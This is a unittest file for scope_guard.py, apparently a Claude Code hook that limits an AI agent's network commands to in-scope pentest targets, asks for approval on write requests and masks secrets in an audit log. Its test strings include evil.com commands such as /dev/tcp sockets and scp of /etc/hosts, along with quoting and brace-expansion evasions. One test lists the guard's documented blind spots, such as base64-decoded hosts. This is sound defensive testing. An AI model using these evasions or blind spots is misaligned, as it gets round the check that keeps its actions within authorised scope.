# Each test runs the hook as a separate process, the way Claude Code does, and
# checks its decision: deny (exit 2), ask (JSON on stdout) or pass (silent).
# Commands are only judged, never executed.
"""Tests for template/.claude/hooks/scope_guard.py. Nothing here uses the network."""

import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

GUARD = Path(__file__).resolve().parents[1] / "template/.claude/hooks/scope_guard.py"

# One scope with every kind of rule. no.wild.lab tests that exclusions beat the
# wildcard, and evil.com (used below) is in no list, so it is "unknown".
SCOPE = {
    "domains.txt": "app.lab\nauth.lab\n",
    "wildcards.txt": "wild.lab\n",
    "ips.txt": "203.0.113.0/24\n",
    "out_of_scope.txt": "no.wild.lab\n*.oos.lab\n",
    "allow_infra.txt": "127.0.0.1\n*.oastify.com\n",
}


# Shared setup and helpers.
class GuardCase(unittest.TestCase):
    # Build a temporary program folder. Variables that change the hook's behavior are
    # removed, so the results do not depend on the caller's environment.
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        (self.dir / "scope").mkdir()
        for name, text in SCOPE.items():
            (self.dir / "scope" / name).write_text(text)
        self.env = {k: v for k, v in os.environ.items()
                    if k not in ("SCOPE_DIR", "SCOPE_GUARD_ASK_WRITES")}
        self.env["CLAUDE_PROJECT_DIR"] = str(self.dir)

    # Run scope_guard.py with the given arguments and input.
    def run_guard(self, *args, stdin=""):
        return subprocess.run([sys.executable, str(GUARD), *args], input=stdin,
                              capture_output=True, text=True, env=self.env, cwd=self.dir)

    def decide(self, tool, tool_input):
        """Run the hook; return 'deny', 'ask' or 'pass' (silent)."""
        event = {"tool_name": tool, "tool_input": tool_input, "cwd": str(self.dir)}
        r = self.run_guard(stdin=json.dumps(event))
        if r.returncode == 2:
            self.assertNotIn("internal error", r.stderr)
            return "deny"
        self.assertEqual(r.returncode, 0, r.stderr)
        if not r.stdout:
            return "pass"
        return json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"]

    # Expect the same decision for each Bash command.
    def check(self, expected, commands):
        for cmd in commands:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.decide("Bash", {"command": cmd}), expected)

    # Expect the same decision for each set of MCP tool arguments.
    def check_mcp(self, expected, inputs):
        for args in inputs:
            with self.subTest(args=args):
                self.assertEqual(self.decide("mcp__burp__send", args), expected)

    # The audit log as text, or "" if nothing was logged.
    def log(self):
        path = self.dir / "logs/scope_guard.jsonl"
        return path.read_text() if path.exists() else ""


# Which hosts are found in a call, and how they are judged.
class Hosts(GuardCase):
    # In-scope and infra hosts, and commands without a host, pass silently.
    def test_in_scope_passes(self):
        self.check("pass", [
            "ls -la", "grep -r foo notes",
            "curl -s http://app.lab/x", "curl https://a.wild.lab/", "dig app.lab",
            "curl http://203.0.113.9/", "nc -z 203.0.113.9 80",
            "curl http://127.0.0.1:8080/", "dig x.oastify.com", "ssh me@app.lab",
            "dig app.lab; ls", "dig app.lab|cat",
        ])

    # Excluded and unknown hosts are denied, with or without a scheme. wild.lab is the
    # apex of a wildcard, which the wildcard does not cover.
    def test_out_of_scope_denied(self):
        self.check("deny", [
            "curl http://test.oos.lab/", "curl http://no.wild.lab/", "curl http://wild.lab/",
            "curl http://evil.com/", "dig evil.com", "ssh me@evil.com",
            "ping 198.51.100.7", "curl --url=evil.com", "echo socket.io",
            "curl http://app.lab/ http://evil.com/",
        ])

    # Shell punctuation or quotes next to a host do not hide it.
    def test_hosts_next_to_metacharacters_denied(self):
        self.check("deny", [
            "dig evil.com; ls", "dig evil.com;ls", "(dig evil.com)", "x=$(dig evil.com)",
            "dig evil.com|cat", "dig evil.com&", "true&&dig evil.com&&ls", "x=`dig evil.com`",
            "dig evil.com>out", "nc evil.com<in", "bash -c 'dig evil.com'",
            'bash -c "dig evil.com; ls"', "dig 'evil.com'", 'dig ev"il".com',
            "ping 198.51.100.7;ls", "dig evil.com\nls", "echo 'unbalanced; dig evil.com;",
        ])

    # scp and rsync style targets: user@host:path, host:path and host::module.
    def test_user_at_host_path(self):
        self.check("deny", [
            "scp f me@evil.com:/tmp", "scp me@evil.com:f.txt .", "scp evil.com:/etc/hosts .",
            "rsync -a d/ me@evil.com:dir/", "rsync evil.com::module .", "ssh me:pw@evil.com",
            "scp f me@198.51.100.7:/tmp", "scp f me@evil.com:a@b", "scp f 'me@evil.com:/tmp';ls",
        ])
        self.check("pass", ["scp f me@app.lab:/tmp", "rsync -a d/ me@203.0.113.9:dir/",
                            "nc app.lab:80", "grep -n foo notes.txt:12"])

    # bash network paths. A variable host cannot be checked, so it is denied.
    def test_dev_tcp(self):
        self.check("deny", [
            "echo > /dev/tcp/evil.com/80", "exec 3<>/dev/tcp/evil.com/80", "cat </dev/udp/evil.com/53",
            "echo >/dev/tcp/198.51.100.7/80", 'echo >/dev/tcp/"evil.com"/80',
            "echo >/dev/tcp/evil/80", "echo >/dev/tcp/$H/80", "bash -c 'echo >/dev/tcp/evil.com/80'",
        ])
        self.check("pass", ["echo > /dev/tcp/app.lab/80", "ls 2>/dev/null"])

    # Hosts that only appear after brace or ${VAR:-default} expansion. The last pass
    # case has 2^40 combinations and must not hang.
    def test_brace_expansion(self):
        self.check("deny", [
            "dig {evil.com,a}", "dig {a,evil.com}", "dig evil.{com,net}", "dig {www,api}.evil.com",
            "dig ev{il,en}.com", "dig {a,{b,evil.com}}", "dig a{1..3}.evil.com",
            "dig ${H:-evil.com}", "scp f me@{evil.com,a}:/tmp", "curl http://{evil.com,app.lab}/",
        ])
        self.check("pass", ["dig {app.lab,a.wild.lab}", "dig {a,b}.wild.lab", "touch {a,b}.txt",
                            "echo " + "{a,b}" * 40])

    # Words with a file extension, or naming an existing file, are not hosts.
    def test_file_names_are_not_hosts(self):
        (self.dir / "data.lab").write_text("")
        self.check("pass", ["cat notes.txt;ls", "cat data.lab|wc", "python3 tool.py>out.json"])

    def test_known_limits(self):
        # Documented blind spots. Update the docs if one of these changes.
        (self.dir / "bare.sh").write_text("dig evil.com\n")
        (self.dir / "big.py").write_text('get("http://evil.com/")\n' + "#" * 1_000_000)
        self.check("pass", ["dig foo.sh", "dig $TARGET", "curl -sL http://app.lab/redirect",
                            "ssh intranet", "bash bare.sh", "python3 big.py",
                            "echo ZXZpbC5jb20= | base64 -d | xargs dig"])

    # WebFetch calls are judged by their URL.
    def test_webfetch(self):
        self.assertEqual(self.decide("WebFetch", {"url": "http://app.lab/"}), "pass")
        self.assertEqual(self.decide("WebFetch", {"url": "http://evil.com/"}), "deny")

    # Unreadable input, or a scope without assets, denies network calls.
    def test_bad_input_and_missing_scope_fail_closed(self):
        self.assertEqual(self.run_guard(stdin="not json").returncode, 2)
        for name in ("domains.txt", "wildcards.txt", "ips.txt"):
            (self.dir / "scope" / name).unlink()
        self.check("deny", ["curl http://app.lab/"])
        self.check("pass", ["ls"])


# Which calls need approval because they may change state.
class Writes(GuardCase):
    # Every spelling of a write method or request body asks.
    def test_curl_and_wget_writes_ask(self):
        self.check("ask", [
            "curl -X POST http://app.lab/", "curl -XPOST http://app.lab/",
            "curl -sXPOST http://app.lab/", "curl -sX PUT http://app.lab/",
            "curl -X'DELETE' http://app.lab/", 'curl "-X" "PATCH" http://app.lab/',
            "curl --request=DELETE http://app.lab/", "curl --request post http://app.lab/",
            "curl -d a=1 http://app.lab/", "curl -sd 'rating=1' http://app.lab/api",
            "curl -d'a=1' http://app.lab/", "curl --json '{}' http://app.lab/",
            "curl -T./f http://app.lab/", "wget --post-data=a http://app.lab/",
        ])

    # Read-only methods pass, and -x (proxy) is not mistaken for -X.
    def test_reads_do_not_ask(self):
        self.check("pass", [
            "curl -X GET http://app.lab/", "curl -sXGET http://app.lab/",
            "curl -X OPTIONS http://app.lab/", "curl -x http://127.0.0.1:8080 http://app.lab/",
            "wget http://app.lab/",
        ])

    # Scope is checked before state changes.
    def test_out_of_scope_write_is_denied_not_asked(self):
        self.check("deny", ["curl -XPOST http://evil.com/"])

    # SCOPE_GUARD_ASK_WRITES=0 disables the prompt.
    def test_ask_can_be_turned_off(self):
        self.env["SCOPE_GUARD_ASK_WRITES"] = "0"
        self.check("pass", ["curl -XPOST http://app.lab/"])

    # Running a script is judged by the URLs inside it: in scope asks, out of scope is
    # denied, and infra or commented-out URLs pass.
    def test_scripts(self):
        write = lambda name, text: (self.dir / name).write_text(text)
        write("post.py", 'import requests\nrequests.post("http://app.lab/api")\n')
        write("get.sh", "curl http://app.lab/\n")
        write("bad.py", 'get("http://evil.com/")\n')
        write("local.py", "print(1)\n")
        write("infra.py", 'get("http://127.0.0.1/")\n')
        write("comment.py", "# http://app.lab/\n")
        self.check("ask", ["python3 post.py", "bash get.sh", "python3 post.py;ls",
                           "(python3 post.py)", "bash<get.sh", "bash -c 'python3 post.py'"])
        self.check("deny", ["python3 bad.py", "python3 bad.py;ls", "python3 post.py bad.py"])
        self.check("pass", ["python3 local.py", "python3 infra.py", "python3 comment.py"])

    # Running a script asks in all its forms; reading or listing it does not.
    def test_only_executed_scripts_ask(self):
        for name in ("post.py", "post.sh", "post.js"):
            (self.dir / name).write_text('fetch("http://app.lab/api")\n')
        (self.dir / "local.py").write_text("print(1)\n")
        full = self.dir / "post.sh"
        self.check("ask", [
            "python3 post.py", "python post.py", "python3.11 -u post.py", "/usr/bin/python3 post.py",
            "bash post.sh", "sh post.sh", "zsh post.sh", "node post.js", "ruby post.py",
            "perl post.py", "php post.py", "./post.sh", f"{full} arg", "source post.sh", ". ./post.sh",
            "cat post.sh | bash", "cat post.sh |& sh", "bash <(cat post.sh)", "bash 2>&1 post.sh",
            "A=1 ./post.sh", 'A="b c" ./post.sh', "sudo -u bob ./post.sh", "timeout 5 ./post.sh",
            "cd . && ./post.sh", "true; python3 post.py", "ls|xargs ./post.sh", "python3 \\\n post.py",
            "for f in post.py; do python3 $f; done", "f=post.sh; ./$f", "if ./post.sh; then ls; fi",
            "find . -name x -exec ./post.sh {} +", "x=$(./post.sh)", "'./post.sh'", "env python3 post.py",
            "bash -c 'cd .; ./post.sh'", "python3 {post,local}.py", "cat post.py && python3 post.py",
            "{ ./post.sh; }", "f() { ./post.sh; }; f", ">out ./post.sh", "pytest post.py",
        ])
        self.check("pass", [
            "cat post.py", "grep -n fetch post.py", "grep python3 post.py", "head -5 post.sh",
            "tail post.sh", "less post.js", "wc -l post.py | sort", "sed -n 1,5p post.py",
            "cat ./post.sh", "ls -l post.sh;ls", "chmod +x ./post.sh", "sudo cat post.sh",
            "find . -name post.py", "git add post.py", "python3 local.py; cat post.py",
            "grep -E 'a|b' post.js", "cat post.py 2>&1 | head",
        ])

    # Downloaded JavaScript often names third-party hosts. Searching it must work, but
    # running it is denied.
    def test_hosts_in_a_script_count_only_when_it_runs(self):
        js = self.dir / "recon/js/files"
        js.mkdir(parents=True)
        (js / "1.js").write_text('fetch("https://cdn.thirdparty.com/x"); fetch("http://a.oos.lab/")\n')
        self.check("pass", [
            "grep -n fetch recon/js/files/1.js", "grep -rn fetch recon/js/files/*.js",
            "cat recon/js/files/1.js | head", "less recon/js/files/1.js", "wc -l recon/js/files/1.js",
            "head -c 99 recon/js/files/1.js; ls",
        ])
        self.check("deny", [
            "python3 recon/js/files/1.js", "node recon/js/files/1.js", "./recon/js/files/1.js",
            "cat recon/js/files/1.js | node", "grep x recon/js/files/1.js; node recon/js/files/1.js",
            # Hosts in the command itself still count when a script is only read.
            "cat recon/js/files/1.js; dig evil.com", "grep http://evil.com/ recon/js/files/1.js",
        ])

    # A write method is found in raw requests, in method fields at any depth, in
    # name/value pairs and in JSON passed as text.
    def test_mcp_writes_ask(self):
        host = {"targetHostname": "app.lab"}
        self.check_mcp("ask", [
            {**host, "content": "POST /x HTTP/1.1\r\nHost: app.lab\r\n\r\n"},
            {**host, "method": "POST"},
            {**host, "Method": "delete"},
            {**host, ":method": "PATCH"},
            {**host, "pseudoHeaders": {":method": "POST", ":path": "/x"}},
            {**host, "pseudoHeaders": {":METHOD": "PUT"}},
            {**host, "pseudoHeaders": '{":method": "POST"}'},
            {**host, "headers": [{"name": ":method", "value": "POST"}]},
            {**host, "method": ["POST"]},
        ])

    # GET requests, and "POST" in an unrelated field, pass.
    def test_mcp_reads_pass(self):
        host = {"targetHostname": "app.lab"}
        self.check_mcp("pass", [
            {**host, "content": "GET /x HTTP/1.1\r\nHost: app.lab\r\n\r\n"},
            {**host, "pseudoHeaders": {":method": "GET"}},
            {"text": "POST"}, {"count": 5, "method": None}, {"text": "{not json"},
        ])

    # Hosts are found in host fields, Host headers and URLs.
    def test_mcp_out_of_scope_denied(self):
        self.check_mcp("deny", [
            {"targetHostname": "evil.com", ":method": "POST"},
            {"content": "GET / HTTP/1.1\r\nHost: evil.com\r\n\r\n"},
            {"url": "http://evil.com/"},
        ])


# What is written to the audit log. S3CRET marks text that must never appear in it.
class AuditLog(GuardCase):
    # One line per decision. auth.lab checks that a host containing "auth" is not
    # masked as a secret.
    def test_decisions_are_logged(self):
        self.check("pass", ["curl http://auth.lab/"])
        self.check("ask", ["curl -XPOST http://app.lab/"])
        self.check("deny", ["curl http://evil.com/"])
        rows = [json.loads(line) for line in self.log().splitlines()]
        self.assertEqual([r["decision"] for r in rows], ["pass", "ask", "deny"])
        self.assertEqual(rows[0]["hosts"], {"auth.lab": "in_scope"})
        self.assertEqual(rows[0]["input"], "curl http://auth.lab/")

    # Every quoting style of curl's cookie, header, user and data options.
    def test_curl_secrets_masked(self):
        for opts in [
            "-b 'session=S3CRET'", "-b session=S3CRET", "-bsession=S3CRET", "-sb 'a=S3CRET; b=S3CRET'",
            "--cookie 'a=S3CRET'", "--cookie=a=S3CRET", '-b "a=\\"S3CRET\\""', "-b 'a='\"S3CRET\"",
            "-b $'a=S3CRET'", "-H 'X-Api-Key: S3CRET'", '-H "X-Api-Key: S3CRET"',
            "-H X-Api-Key:S3CRET", "-sH 'X-Session-Id: S3CRET'", "--header 'X-Access-Token: S3CRET'",
            "--header='X-Auth: S3CRET'", "-H 'Authorization: Basic S3CRET'",
            "-H 'Cookie: a=\"S3CRET\"'", "-H 'authorization: Digest u=\"S3CRET\"'",
            "-H 'Accept: eyJhbGciOiJIUzI1NiJ9.S3CRET.S3CRET'",
            "-u me:S3CRET", "-ume:S3CRET", "-su 'me:S3CRET'", '--user "me:S3CRET"', "--user=me:S3CRET",
            "-U me:S3CRET", "--proxy-user me:S3CRET", "-d 'user=a&password=S3CRET'",
            "-d '{\"password\": \"S3CRET\"}'",
        ]:
            with self.subTest(opts=opts):
                self.decide("Bash", {"command": f"curl {opts} http://app.lab/"})
                last = self.log().splitlines()[-1]
                self.assertNotIn("S3CRET", last)
                self.assertIn("masked>", last)

    # Secrets in URLs, for all three kinds of tool: 8 URLs x 3 tools = 24 masks.
    def test_url_secrets_masked(self):
        for url in [
            "http://app.lab/?token=S3CRET", "http://app.lab/?a=1&api_key=S3CRET&b=2",
            "http://app.lab/?sessionId=S3CRET", "http://app.lab/?X-Auth=S3CRET#x",
            "http://app.lab/?user[password]=S3CRET", "http://app.lab/?client_secret=S3CRET",
            "http://app.lab/#access_token=S3CRET", "http://me:S3CRET@app.lab/",
        ]:
            with self.subTest(url=url):
                self.decide("Bash", {"command": f"curl '{url}'"})
                self.decide("WebFetch", {"url": url})
                self.decide("mcp__burp__send", {"host": "app.lab", "content": f"GET {url} HTTP/1.1\r\n"})
                self.assertNotIn("S3CRET", self.log())
        self.assertEqual(self.log().count("masked>"), 24)

    # Masking stops at the end of the secret value.
    def test_url_mask_keeps_other_parameters(self):
        self.decide("Bash", {"command": "curl 'http://app.lab/?a=1&token=S3CRET&b=2' -v"})
        self.assertIn("?a=1&token=<masked>&b=2' -v", self.log())

    # --token style options and API_TOKEN=... assignments.
    def test_secret_arguments_masked(self):
        for args in ["--token S3CRET", "--token=S3CRET", "--password 'S3CRET x S3CRET'",
                     '--api-key "S3CRET"', "--api-key=-S3CRET", "--client-secret S3CRET",
                     "--auth-token S3CRET", "--PASSWORD S3CRET", "'--token' S3CRET"]:
            with self.subTest(args=args):
                self.decide("Bash", {"command": f"tool {args} http://app.lab/"})
                last = self.log().splitlines()[-1]
                self.assertNotIn("S3CRET", last)
                self.assertIn("http://app.lab/", last)
        self.decide("Bash", {"command": "API_TOKEN=S3CRET tool http://app.lab/"})
        self.assertNotIn("S3CRET", self.log())

    # -u outside curl, and flags without a value, are logged unchanged.
    def test_ordinary_arguments_stay_readable(self):
        for cmd in ["sort -u f http://app.lab/", "tool --no-auth -v --url http://app.lab/x?id=5"]:
            self.decide("Bash", {"command": cmd})
            self.assertEqual(json.loads(self.log().splitlines()[-1])["input"], cmd)

    # Headers without a secret name are logged unchanged.
    def test_ordinary_headers_stay_readable(self):
        self.check("pass", ["curl -H 'Accept: text/html' -c jar http://app.lab/"])
        self.assertIn("Accept: text/html", self.log())

    # The log keeps 300 characters. Masking must come first, or a secret cut in half
    # would no longer be recognized.
    def test_secret_cut_by_truncation_is_masked(self):
        self.decide("Bash", {"command": "curl http://app.lab/" + "a" * 260 + " -b 'x=S3CRET" + "b" * 99 + "'"})
        self.assertNotIn("S3CRET", self.log())

    # Repetitive input that makes careless regexes very slow. A hook that times out
    # does not block the call.
    def test_masking_large_input_is_fast(self):
        for tool, args in [
            ("mcp__burp__send", {"host": "app.lab", "content": "key" * 30000}),
            ("Bash", {"command": "echo " + "--key" * 20000}),
            ("Bash", {"command": "echo " + "?key" * 20000}),
            ("Bash", {"command": "echo " + "{a,b}" * 5000}),
        ]:
            event = {"tool_name": tool, "tool_input": args, "cwd": str(self.dir)}
            with self.subTest(tool=tool, start=str(args)[:30]):
                subprocess.run([sys.executable, str(GUARD)], input=json.dumps(event), text=True,
                               capture_output=True, env=self.env, check=True, timeout=10)

    # "author" and "authority" contain "auth" but are not secrets.
    def test_authority_and_author_stay_readable(self):
        for args in [
            {"host": "app.lab", "pseudoHeaders": {":method": "GET", ":authority": "app.lab"}},
            {"host": "app.lab", "headers": [{"name": ":authority", "value": "app.lab"}]},
            {"host": "app.lab", "content": ":authority: app.lab\r\nauthor: bob"},
            {"host": "app.lab", "author": "bob", "authors": "bob"},
        ]:
            with self.subTest(args=args):
                self.decide("mcp__burp__send", args)
                self.assertNotIn("masked>", self.log().splitlines()[-1])
        cmd = "tool --author bob 'http://app.lab/?author=bob&authority=x'"
        self.decide("Bash", {"command": cmd})
        self.assertEqual(json.loads(self.log().splitlines()[-1])["input"], cmd)

    # The exclusion must not weaken the masking of real credentials.
    def test_other_auth_names_still_masked(self):
        for name in ["Authorization", "authorisation", "Proxy-Authorization", "X-Auth", "auth",
                     "OAuth", "authorization_code", "author_token", "X-Authenticate"]:
            with self.subTest(name=name):
                self.decide("mcp__burp__send", {"host": "app.lab", "headers": {name: "S3CRET"}})
                self.decide("mcp__burp__send", {"host": "app.lab", "content": f"{name}: S3CRET\r\n"})
                self.decide("Bash", {"command": f"curl -H '{name}: S3CRET' http://app.lab/?{name}=S3CRET"})
                self.assertNotIn("S3CRET", self.log())

    # Secrets in raw messages, header objects, name/value pairs and JSON text.
    def test_mcp_secrets_masked(self):
        for args in [
            {"content": 'GET / HTTP/1.1\r\nHost: app.lab\r\nCookie: a="S3CRET"\r\n\r\n'},
            {"content": "GET / HTTP/1.1\r\nX-Api-Key: S3CRET\r\nHost: app.lab\r\n\r\n"},
            {"host": "app.lab", "headers": {"X-Api-Key": "S3CRET", "cookie": "a=S3CRET"}},
            {"host": "app.lab", "headers": [{"name": "Cookie", "value": "a=S3CRET"}]},
            {"host": "app.lab", "headers": '{"Cookie": "a=S3CRET"}'},
        ]:
            with self.subTest(args=args):
                before = len(self.log().splitlines())
                self.decide("mcp__burp__send", args)
                self.assertEqual(len(self.log().splitlines()), before + 1)
                self.assertNotIn("S3CRET", self.log())


# The two command-line modes.
class FilterAndCheck(GuardCase):
    # --filter keeps in-scope lines only; infra hosts are dropped.
    def test_filter(self):
        lines = "http://app.lab/x\nhttp://evil.com/\na.wild.lab\nno.wild.lab\n127.0.0.1\n203.0.113.5\n"
        r = self.run_guard("--filter", "--scope-dir", "scope", stdin=lines)
        self.assertEqual(r.stdout.split(), ["http://app.lab/x", "a.wild.lab", "203.0.113.5"])

    # --check prints one classification per host.
    def test_check(self):
        r = self.run_guard("--check", "app.lab", "a.oos.lab", "x.oastify.com", "evil.com")
        self.assertEqual(r.stdout.split()[1::2], ["in_scope", "out_of_scope", "infra", "unknown"])


if __name__ == "__main__":
    unittest.main()
